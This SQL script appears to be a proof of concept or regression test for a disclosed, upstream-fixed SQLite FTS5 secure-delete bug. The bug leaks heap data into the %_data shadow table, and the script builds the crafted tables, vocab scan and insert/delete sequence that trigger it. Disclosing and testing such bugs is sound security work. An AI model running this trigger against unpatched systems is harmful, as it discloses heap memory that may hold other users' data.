-- CVE-2026-154742: SQLite forum post ea229da1bf (Q7 / LeoQ7_, 2026-12-16), verbatim.
-- FTS5 secure-delete copies heap data into %_data after a delete and reinsert
-- (fts5SegIterNext leaves bDelete set when an fts5vocab scan advances the hash).
-- Fixed upstream 2026-12-16 by check-in 89c3edfb3a (git 2e21a28e), after 3.55.0.
CREATE VIRTUAL TABLE ft USING fts5(body, content='');
INSERT INTO ft(ft,rank) VALUES('secure-delete',1);
INSERT INTO ft(rowid,body) VALUES(3,'aa'),(4,'zz');
CREATE VIRTUAL TABLE vv USING fts5vocab(ft,instance);
CREATE TABLE dr(i INTEGER PRIMARY KEY,lo);
INSERT INTO dr VALUES(1,'zz'),(2,'a');

BEGIN;
INSERT INTO ft(rowid,body,ft)
SELECT CASE WHEN dr.i=1 THEN 2 ELSE 3 END,
       CASE WHEN dr.i=1 THEN 'a0 aa'
            WHEN vv.term='a0' THEN 'aa'
            ELSE 'aa ' || replace(hex(zeroblob(253)),'00','x ') || 'aa'
       END,
       CASE WHEN dr.i=2 AND vv.term='a0' THEN 'delete' END
FROM dr CROSS JOIN vv
WHERE vv.term>=dr.lo LIMIT 3;
COMMIT;
SELECT rowid FROM ft('aa') ORDER BY rowid;
